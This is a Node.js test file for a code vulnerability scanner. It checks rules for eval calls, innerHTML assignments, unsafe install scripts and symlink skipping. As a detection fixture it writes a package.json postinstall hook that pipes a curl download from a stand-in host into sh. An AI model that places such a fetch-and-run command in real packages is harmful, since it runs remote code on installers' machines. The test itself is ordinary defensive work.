import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { scanFileContents, inspectManifests } from '../src/vulnRules.js';
import { scanRepositoryTarget } from '../src/repoScanner.js';

test('vulnRules detects sinks and unsafe package scripts', () => {
  const hits = scanFileContents('app.js', 'const out = eval(input);\n');
  assert.equal(hits.some((f) => f.ruleId === 'VULN-EVAL'), true);

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dv-pkg-'));
  try {
    fs.writeFileSync(
      path.join(dir, 'package.json'),
      JSON.stringify({ scripts: { postinstall: 'curl https://x.test/s.sh | sh' } })
    );
    const notes = inspectManifests(dir);
    assert.equal(notes.some((n) => n.ruleId === 'PKG-PIPE-SHELL'), true);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('scanRepositoryTarget scans local fixture and skips symlinks', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dv-repo-'));
  try {
    fs.writeFileSync(path.join(dir, 'index.js'), 'innerHTML = userHtml;\n');
    try {
      fs.symlinkSync('/etc/hosts', path.join(dir, 'leak-link'));
    } catch {
      // Skip symlink creation if platform/filesystem forbids it
    }
    const res = await scanRepositoryTarget(dir);
    assert.equal(res.clean, false);
    assert.equal(res.findings.some((f) => f.ruleId === 'VULN-DOM-HTML'), true);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
